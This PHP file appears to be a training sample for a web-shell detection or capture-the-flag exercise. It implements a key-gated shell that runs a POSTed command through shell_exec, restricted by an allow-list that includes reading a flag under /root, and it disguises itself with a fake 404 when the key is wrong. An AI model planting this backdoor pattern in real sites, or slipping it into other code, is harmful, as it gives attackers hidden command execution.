<?php
/**
 * T1505.003 Challenge – Web Shell (Educational Demonstration)
 * Simulates an attacker-planted web shell for detection and analysis training.
 * In a real compromise, this file would be placed in the web root.
 */
// Obfuscated-looking but benign for training
$k = $_GET['k'] ?? '';
if ($k === 'hacktify_training_key') {
    $cmd = $_POST['cmd'] ?? 'id';
    // Only allow safe commands in training environment
    $allowed = ['id','whoami','hostname','uname -a','cat /root/.flags/flag.txt'];
    if (in_array($cmd, $allowed)) {
        echo '<pre>' . htmlspecialchars(shell_exec($cmd)) . '</pre>';
    } else {
        echo '<pre>Command not in allowed list for training safety.</pre>';
    }
} else {
    // Disguise as normal file when key is wrong
    header('HTTP/1.0 404 Not Found');
    echo '404 Not Found';
}
?>
